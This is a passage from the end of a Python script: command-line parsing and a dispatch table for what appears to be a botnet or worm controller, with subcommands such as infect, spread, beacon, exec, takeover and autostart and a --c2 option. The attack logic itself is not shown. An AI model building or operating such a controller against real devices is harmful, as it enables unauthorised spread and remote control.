    p = cs.add_parser('verify'); p.add_argument('--c2', default='')
    p = cs.add_parser('repair'); p.add_argument('device', nargs='?'); p.add_argument('--c2', default='')
    p = cs.add_parser('beacon'); p.add_argument('--c2', default='')
    p = cs.add_parser('exec'); p.add_argument('--device', default='')
    p.add_argument('--command', default=''); p.add_argument('--c2', default='')
    p = cs.add_parser('gather'); p.add_argument('device', nargs='?')
    p.add_argument('--fresh', action='store_true')
    p = cs.add_parser('visitors'); p.add_argument('--c2', default='')
    p = cs.add_parser('set')
    p.add_argument('device')
    p.add_argument('--host-spec', default='')
    p = cs.add_parser('autostart')
    p.add_argument('device', nargs='?')
    p.add_argument('--off', action='store_true')
    p = cs.add_parser('infect')
    p.add_argument('--src', default='')
    p.add_argument('--max-hops', type=int, default=3)
    p.add_argument('--c2', default='')
    cs.add_parser('devices')
    cs.add_parser('tick')
    cs.add_parser('stop')
    cs.add_parser('go')
    cs.add_parser('status')
    cs.add_parser('takeover')

    a = ap.parse_args()
    if a.group != 'ctl':
        ap.print_help()
        return
    st = load_state(a.state)
    handlers = {
        'new': lambda: (cmd_new(st, a), save_state(a.state, st)), 'bind': lambda: (cmd_bind(st, a), save_state(a.state, st)),
        'authorize': lambda: (cmd_authorize(st, a), save_state(a.state, st)),
        'land': lambda: (cmd_land(st, a), save_state(a.state, st)),
        'ack': lambda: (cmd_ack(st, a), save_state(a.state, st)),
        'remote': lambda: (cmd_remote(st, a), save_state(a.state, st)),
        'spread': lambda: cmd_spread(st, a),
        'verify': lambda: cmd_verify(st, a),
        'repair': lambda: cmd_repair(st, a),
        'beacon': lambda: cmd_beacon(st, a),
        'exec': lambda: cmd_exec(st, a),
        'gather': lambda: cmd_gather(st, a),
        'visitors': lambda: cmd_visitors(st, a),
        'set': lambda: (cmd_set(st, a), save_state(a.state, st)),
        'autostart': lambda: cmd_autostart(st, a),
        'infect': lambda: (cmd_infect(st, a), save_state(a.state, st)),
        'devices': lambda: cmd_devices(st, a),
        'tick': lambda: cmd_tick(st, a),
        'stop': lambda: cmd_stopgo(st, a, False),
        'go': lambda: cmd_stopgo(st, a, True),
        'status': lambda: cmd_status(st, a),
        'takeover': lambda: cmd_takeover(st, a),
    }
    handlers[a.cmd]()


if __name__ == '__main__':
    main()
